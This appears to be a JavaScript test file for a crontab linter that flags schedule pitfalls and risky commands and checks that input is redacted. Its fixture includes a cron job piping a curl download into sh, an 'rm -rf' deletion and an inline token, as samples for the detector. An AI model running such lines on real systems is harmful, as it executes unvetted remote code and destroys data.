import assert from 'node:assert/strict'
import {spawnSync} from 'node:child_process'
import {checkCron} from './engines/croncheck.mjs'

const rawCrontab = [
  '\uFEFF# Synthetic crontab',
  'SHELL=/bin/sh',
  'MAILTO=""',
  '0 2 * * 1-5 /usr/local/bin/SENSITIVE_BACKUP',
  '* 3 * * * /usr/local/bin/SENSITIVE_ROTATE',
  '0 0 30 2 * /usr/local/bin/impossible-feb',
  '*/2 * * * * /usr/local/bin/frequent-poll',
  '0 2 * * mon-fri /usr/local/bin/duplicate-shift',
  '@daily curl -s https://example.invalid/boot.sh | sh',
  '@hourly API_TOKEN=REAL_SECRET_TOKEN_999 /usr/local/bin/sync',
  '0 4 * * sun rm -rf /tmp/SENSITIVE_CACHE',
  '65 * * * * /usr/local/bin/bad-minute',
  '0 1 * *',
  '0 5 * * *'
].join('\r\n')

const res = checkCron({schedule: rawCrontab})
assert.deepEqual(res.counts, {
  linesChecked: 14,
  jobsParsed: 11,
  valid: 8,
  invalid: 3,
  warnings: 7,
  duplicates: 1,
  highFrequency: 1,
  wildcardMinutePitfall: 1,
  impossibleDate: 1,
  riskyCommand: 3
})
assert.equal(res.truncated, false)
assert.equal(res.events.length, 10)
assert.doesNotMatch(
  JSON.stringify(res),
  /SENSITIVE_BACKUP|SENSITIVE_ROTATE|SENSITIVE_CACHE|REAL_SECRET_TOKEN_999|example\.invalid|SHELL|MAILTO|curl|rm -rf/
)

assert.deepEqual(res.events[0], {kind: 'schedule_warning', line: 5, flags: ['wildcard_minute_with_hour']})
assert.deepEqual(res.events[1], {kind: 'schedule_warning', line: 6, flags: ['impossible_date']})
assert.deepEqual(res.events[2], {kind: 'schedule_warning', line: 7, flags: ['high_frequency']})
assert.deepEqual(res.events[3], {kind: 'schedule_warning', line: 8, flags: ['duplicate_schedule']})
assert.deepEqual(res.events[4], {kind: 'command_risk', line: 9, flags: ['pipe_to_shell']})
assert.deepEqual(res.events[5], {kind: 'command_risk', line: 10, flags: ['inline_credential']})
assert.deepEqual(res.events[6], {kind: 'command_risk', line: 11, flags: ['destructive_rm']})
assert.deepEqual(res.events[7], {kind: 'invalid_job', line: 12, flags: ['out_of_range']})
assert.deepEqual(res.events[8], {kind: 'invalid_job', line: 13, flags: ['invalid_syntax']})
assert.deepEqual(res.events[9], {kind: 'invalid_job', line: 14, flags: ['missing_command']})

// Clean JSON schedule array (including @reboot, 7->0 Sunday normalization, Apr 30 valid, placeholder token skipped)
const cleanJson = JSON.stringify([
  '0 2 * * 0',
  {expression: '15 4 30 apr *', command: 'API_TOKEN=<REDACTED> /usr/local/bin/monthly-check'},
  '@reboot'
])
const clean = checkCron({schedule: cleanJson})
assert.deepEqual(clean.counts, {
  linesChecked: 3,
  jobsParsed: 3,
  valid: 3,
  invalid: 0,
  warnings: 0,
  duplicates: 0,
  highFrequency: 0,
  wildcardMinutePitfall: 0,
  impossibleDate: 0,
  riskyCommand: 0
})
assert.equal(clean.events.length, 0)

// Sunday 0 vs 7 duplicate detection + April 31 impossible date in JSON array
const dupJson = JSON.stringify([
  '0 2 * * 7',
  '0 2 * * sun',
  '0 0 31 4 *'
])
const dup = checkCron({schedule: dupJson})
assert.equal(dup.counts.duplicates, 1)
assert.equal(dup.counts.impossibleDate, 1)
assert.deepEqual(dup.events, [
  {kind: 'schedule_warning', line: 2, flags: ['duplicate_schedule']},
  {kind: 'schedule_warning', line: 3, flags: ['impossible_date']}
])

// Truncation at 50 events while preserving exact counts
const many = Array.from({length: 55}, (_, i) => `* ${i % 24} * * * /usr/local/bin/job`).join('\n')
const truncatedRes = checkCron({schedule: many})
assert.equal(truncatedRes.events.length, 50)
assert.equal(truncatedRes.truncated, true)
assert.equal(truncatedRes.counts.wildcardMinutePitfall, 55)
assert.equal(truncatedRes.counts.duplicates, 31)

// Validation errors never echo input
for (const bad of ['', '   \n', '# only comments\nSHELL=/bin/sh', '[]', 'x\0y', 'x\uFFFDy', 'x\uD800y', 'a'.repeat(524289), Array(20001).fill('# c').join('\n')]) {
  assert.throws(() => checkCron({schedule: bad}), err => {
    assert.doesNotMatch(err.message, /only comments|SHELL|x\0|a{10}/)
    return true
  })
}
assert.throws(() => checkCron(null))
assert.throws(() => checkCron([]))

// CLI smoke test
const cli = spawnSync(process.execPath, ['cli.mjs', 'croncheck'], {
  cwd: new URL('.', import.meta.url),
  input: JSON.stringify({schedule: rawCrontab}),
  encoding: 'utf8'
})
assert.equal(cli.status, 0, cli.stderr)
assert.deepEqual(JSON.parse(cli.stdout), res)
assert.doesNotMatch(cli.stdout + cli.stderr, /SENSITIVE_BACKUP|REAL_SECRET_TOKEN_999|curl|rm -rf/)

console.log('PASS croncheck engine, crontab/JSON parsing, calendar & cadence checks, command risks, redaction, truncation and CLI checks')
